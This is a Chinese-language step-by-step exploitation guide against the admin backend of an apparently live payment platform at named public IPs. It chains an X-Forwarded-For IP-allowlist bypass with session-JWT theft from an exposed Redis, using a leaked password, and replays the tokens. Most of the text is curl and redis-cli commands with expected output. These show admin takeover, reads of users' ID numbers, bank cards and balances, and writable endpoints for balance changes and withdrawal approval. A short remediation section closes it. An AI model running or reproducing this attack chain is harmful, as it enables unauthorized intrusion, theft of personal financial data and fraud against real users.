# vietnam-travel 管理后台：XFF 绕过 IP 白名单 + Redis 会话 JWT 重放 → 管理员接管

## 适用面 / 前置条件

- 目标为同运营方拆端口部署的 Spring Boot 资金盘/支付后台，context path 形如 `/vietnam-travel-admin`、`/new-pay-admin`、`/web-site-admin`，**裸 IP:端口直连**（本例 `34.92.225.127:8991`），前面无 CDN/网关改写。
- 后台的「登录 IP 白名单」取自请求头里的 IP，未校验请求是否来自可信代理 → 客户端可控。
- 会话以 JWT 形式存在服务端 Redis：键 `vietnam-travel-admin:token:<userId>`，`Authorization: <JWT>`（裸 token，无 Bearer 前缀），**未与来源 IP/设备绑定**，TTL 数万秒。
- 已从泄露的配置拿到 Redis 口令（来源：公开 Git 仓 / 对象桶里的 fat JAR / MySQL `nacos.config_info` 的 application-dev.yml）。
- Redis 6379 可从公网直连（本例与 Web 服务不在同一台机器）。

## Step 1｜基线：先证明 IP 白名单真的在拦（必须与绕过同一时刻做）

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"userId":"x","pageNum":1,"pageSize":1}' \
  'http://34.92.225.127:8991/vietnam-travel-admin/api/withdraw/v1/list'
# → {"code":4102,"msg":"未添加IP白名单，禁止登录，请联系系统管理员添加IP白名单！","data":null}
```

`4102` 是白名单拦截的业务码，不是接口不存在（后者一般是 404/白页）。这一发必须留档，否则无法区分「白名单绕过」和「本来就没鉴权」。

## Step 2｜绕过：只加一个请求头

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 127.0.0.1' \
  -d '{"userId":"x","pageNum":1,"pageSize":1}' \
  'http://34.92.225.127:8991/vietnam-travel-admin/api/withdraw/v1/list'
# → {"code":4000,"msg":"当前登录过期，请重新登录！","data":null}
```

**核心判据：4102 → 4000**。响应码变了 = 请求已穿过 IP 白名单、进入业务鉴权拦截器，此时只差一个有效会话。

如果 `127.0.0.1` 不生效，按顺序换：`::1`、`127.0.0.2`、`10.0.0.1`、`192.168.1.1`；头名也一并轮换：`X-Real-IP`、`Client-IP`、`X-Client-IP`、`X-Originating-IP`、`Forwarded: for=127.0.0.1`。
最稳的做法是从数据库的 `admin_white_list` / 配置里读出真实白名单 IP 段，直接伪造那个值。

## Step 3｜从 Redis 取活体会话 JWT

```python
# python3 直连，不依赖 redis-cli
import socket
HOST, PORT = "34.96.162.216", 6379
PASS = "<REDACTED>"          # 来自泄露的 application-dev.yml
s = socket.create_connection((HOST, PORT), timeout=10)
# 最小 RESP 客户端：AUTH → SCAN MATCH → GET
```

标准 redis-cli 写法：

```bash
redis-cli -h 34.96.162.216 -p 6379 -a '<REDACTED>'
> SCAN 0 MATCH vietnam-travel-admin:token:* COUNT 1000
> GET vietnam-travel-admin:token:<userId>
> TTL vietnam-travel-admin:token:<userId>     # 数万秒 = 活体
```

返回的是 HS256 JWT，payload 明文含 `userId` / `loginAccount` / `roleId`。

注意事项：
- 生产 Redis 用 `SCAN` 不要用 `KEYS`（后者在大库上会阻塞）。
- 同一套前缀规律可直接套到其他拆分后台：`new-pay-admin:token:*`、`xxx-admin:token:*`、`xxx:session:*`。
- 没有 Redis 口令时的替代路径：MySQL 里 `admin_user_info` 的明文 `google_secret` + 加盐 SHA256 口令离线还原（另一条独立条目）；或直接改库。

## Step 4｜重放：拿到后台数据

```bash
curl -sS --noproxy '*' \
  -H 'X-Forwarded-For: 127.0.0.1' \
  -H 'Authorization: <上一步取到的 JWT>' \
  -H 'Content-Type: application/json' \
  -d '{"userId":"<token 里的 userId>","pageNum":1,"pageSize":2}' \
  'http://34.92.225.127:8991/vietnam-travel-admin/api/userManagement/v1/userList'
# → {"code":200,"msg":"成功！","data":{"records":[...],"total":51}}
```

关键细节：**请求体里的 `userId` 必须与 JWT payload 里的 `userId` 一致**，部分接口会拿它做二次身份比对。

读详情证影响（只读，不改数据）：

```bash
curl -sS --noproxy '*' \
  -H 'X-Forwarded-For: 127.0.0.1' -H 'Authorization: <JWT>' \
  -H 'Content-Type: application/json' \
  -d '{"userId":"<token uid>","userNo":"<列表里的 userNo>"}' \
  'http://34.92.225.127:8991/vietnam-travel-admin/api/userManagement/v1/userDetail'
# → userBasicInfo.userPhone / realName / idNumber
# → userPaymentInfoList[].bankNumber
# → userFundsInfo.walletBalance
```

## Step 5｜摸清可写面（这一步只取证，不执行写操作，除非有明确授权）

```bash
curl -sS --noproxy '*' -H 'X-Forwarded-For: 127.0.0.1' \
  'http://34.92.225.127:8991/vietnam-travel-admin/v3/api-docs' -o api-docs.json
# 200，本例 206 条接口；重点看：
#   /api/userBalanceAdjustment/v1/save   余额调整（直接改用户钱包）
#   /api/withdraw/v1/review              提现审核（放行未审核出金）
#   /api/userResetPassword               重置用户密码
```

同一服务的 OpenAPI 往往不需要任何 token，只要过了 XFF 白名单。可写接口的存在即证明「管理员权限实际可用」，不必真的提交写请求。

## 判定成立的最小证据链

1. 无 XFF → 4102；有 XFF → 4000（白名单绕过）
2. Redis 中取到未过期 JWT（TTL > 0，payload 含管理员 roleId）
3. 带 JWT + XFF 调 `userList` → `code:200` 且 `total > 0`
4. `userDetail` 返回真实业务字段（手机号/证件号/银行卡/余额）

## 常见失败原因（先排查这些，别误判为不可利用）

- 拿到了 4102 就下结论「有白名单打不了」——恰恰相反，4102 才说明该头有效。
- 换 XFF 后仍是 4102：白名单可能比对的是**真实出口 IP** 或只认 `X-Real-IP`/`Forwarded`；换头名，或从 DB `admin_white_list` 表读出真实值。
- 带 JWT 仍返回 4000：token 已过期（用 `TTL` 确认）、或 `userId` 与 token 不匹配、或该接口要求更高角色（换 `withdraw`/`admin` 命名空间下的接口再试）。
- 所有请求返回 200 但是 HTML/代理页：本机有 TUN/系统代理，必须 `--noproxy '*'`（python 用 `urllib ProxyHandler({})` / `requests trust_env=False`）。
- 判断「是不是恰好本来就不校验」：必须保留 Step 1 的不带头基线；只有「同接口、同 body、仅差一个头」的码变化才算绕过证据。

## 修复建议（给报告用）

- IP 白名单必须取 TCP 层对端地址，或仅在确认请求来自可信反代（配置了 `server.forward-headers-strategy` + 固定代理网段）时才信任 XFF，且取最右侧可信值。
- 会话令牌绑定 IP/UA 指纹，或改为短 TTL + 刷新令牌；Redis 不应对公网开放，口令不得硬编码在应用配置/仓库中。